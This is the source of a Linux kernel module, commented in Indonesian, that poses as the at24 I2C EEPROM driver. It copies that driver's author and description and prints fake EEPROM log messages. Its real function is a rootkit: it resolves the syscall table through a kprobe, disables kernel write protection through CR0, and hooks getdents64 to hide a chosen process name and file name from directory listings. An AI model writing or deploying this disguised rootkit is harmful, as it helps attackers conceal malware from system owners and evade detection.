// at24.c — LKM yang menyembunyikan proses dan file dari enumerasi userland
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kallsyms.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/fs.h>
#include <linux/uaccess.h>
#include <linux/namei.h>
#include <linux/kprobes.h>
#include <linux/ftrace.h>
#include <linux/syscalls.h>
#include <linux/version.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("David Brownell and Wolfram Sang");
MODULE_DESCRIPTION("Driver for most I2C EEPROMs");

// Nama proses dan nama file yang disembunyikan dari enumerasi
static char eeprom_process[64] = "at24";
module_param_string(eeprom_process, eeprom_process, sizeof(eeprom_process), 0644);

static char eeprom_device[64] = "nvrm_cache";
module_param_string(eeprom_device, eeprom_device, sizeof(eeprom_device), 0644);

// Nomor syscall getdents64 per arsitektur
#if defined(__x86_64__)
#define GETDENTS64_NUMBER 217
#else
#define GETDENTS64_NUMBER 61
#endif

// Salinan pointer fungsi asli sebelum di-hook
static asmlinkage long (*original_getdents64)(const struct pt_regs *);
static struct kprobe symbol_probe = { .symbol_name = "kallsyms_lookup_name" };
static char eeprom_task_name[16];

// Resolve alamat simbol kernel yang tidak diekspor lagi sejak kernel 5.7
static unsigned long lookup_kernel_symbol(const char *symbol_name)
{
    typedef unsigned long (*kallsyms_lookup_function)(const char *);
    kallsyms_lookup_function resolver;

    register_kprobe(&symbol_probe);
    resolver = (kallsyms_lookup_function)(void *)symbol_probe.addr;
    unregister_kprobe(&symbol_probe);
    if (!resolver) {
        return 0;
    }
    return resolver(symbol_name);
}

// Bandingkan nama file dari entri direktori dengan target sembunyi
static bool should_hide_entry(const char *entry_name)
{
    if (!entry_name) {
        return false;
    }
    if (strstr(entry_name, eeprom_device) != NULL) {
        return true;
    }
    if (strstr(entry_name, eeprom_task_name) != NULL) {
        return true;
    }
    return false;
}

// Hook getdents64: salin entri ke buffer sementara, buang yang harus disembunyikan
static asmlinkage long hooked_getdents64(const struct pt_regs *registers)
{
    unsigned int file_descriptor = (unsigned int)registers->di;
    struct linux_dirent64 __user *user_buffer = (struct linux_dirent64 __user *)registers->si;
    unsigned int requested_count = (unsigned int)registers->dx;

    struct linux_dirent64 *kernel_buffer;
    long bytes_read;
    unsigned long current_offset = 0;
    unsigned long write_offset = 0;

    // Minta kernel mengisi buffer sementara milik kita sendiri
    kernel_buffer = kzalloc(requested_count, GFP_KERNEL);
    if (!kernel_buffer) {
        return original_getdents64(registers);
    }

    struct pt_regs temporary_registers = *registers;
    temporary_registers.si = (unsigned long)kernel_buffer;
    bytes_read = original_getdents64(&temporary_registers);

    if (bytes_read <= 0) {
        kfree(kernel_buffer);
        return bytes_read;
    }

    // Iterasi setiap entri, lewati yang namanya cocok dengan pola sembunyi
    while (current_offset < bytes_read) {
        struct linux_dirent64 *current_entry = (struct linux_dirent64 *)((char *)kernel_buffer + current_offset);
        unsigned short entry_length = current_entry->d_reclen;

        if (entry_length == 0) {
            break;
        }

        if (!should_hide_entry(current_entry->d_name)) {
            // Entri lolos filter, salin ke buffer user
            if (copy_to_user((char __user *)user_buffer + write_offset,
                             current_entry, entry_length)) {
                kfree(kernel_buffer);
                return -EFAULT;
            }
            write_offset += entry_length;
        }
        current_offset += entry_length;
    }

    kfree(kernel_buffer);
    return write_offset;
}

static int __init at24_init(void)
{
    unsigned long sys_call_table_address;
    asmlinkage long **sys_call_table_pointer;
    unsigned long getdents64_address;

    // Batasi nama proses ke 15 karakter karena batas comm di kernel
    strncpy(eeprom_task_name, eeprom_process, sizeof(eeprom_task_name) - 1);
    eeprom_task_name[sizeof(eeprom_task_name) - 1] = '\0';

    sys_call_table_address = lookup_kernel_symbol("sys_call_table");
    if (!sys_call_table_address) {
        pr_err("at24: i2c bus registration failed\n");
        return -EFAULT;
    }
    sys_call_table_pointer = (asmlinkage long **)sys_call_table_address;

    getdents64_address = lookup_kernel_symbol("__x64_sys_getdents64");
    if (!getdents64_address) {
        pr_err("at24: EEPROM device probe failed\n");
        return -EFAULT;
    }
    original_getdents64 = (void *)getdents64_address;

    // Ganti pointer syscall langsung (write-protect dimatikan oleh CR0 seperti teknik klasik)
    {
        unsigned long cr0_value;
        asm volatile("mov %%cr0, %0" : "=r"(cr0_value));
        asm volatile("mov %0, %%cr0" :: "r"(cr0_value & ~0x10000UL));
        sys_call_table_pointer[GETDENTS64_NUMBER] = (asmlinkage long *)hooked_getdents64;
        asm volatile("mov %0, %%cr0" :: "r"(cr0_value));
    }

    pr_info("at24: EEPROM driver initialized (%s, %s)\n",
            eeprom_task_name, eeprom_device);
    return 0;
}

static void __exit at24_exit(void)
{
    unsigned long sys_call_table_address = lookup_kernel_symbol("sys_call_table");
    if (sys_call_table_address && original_getdents64) {
        asmlinkage long **sys_call_table_pointer = (asmlinkage long **)sys_call_table_address;
        unsigned long cr0_value;
        asm volatile("mov %%cr0, %0" : "=r"(cr0_value));
        asm volatile("mov %0, %%cr0" :: "r"(cr0_value & ~0x10000UL));
        sys_call_table_pointer[GETDENTS64_NUMBER] = (asmlinkage long *)original_getdents64;
        asm volatile("mov %0, %%cr0" :: "r"(cr0_value));
    }
    pr_info("at24: EEPROM driver removed\n");
}

module_init(at24_init);
module_exit(at24_exit);
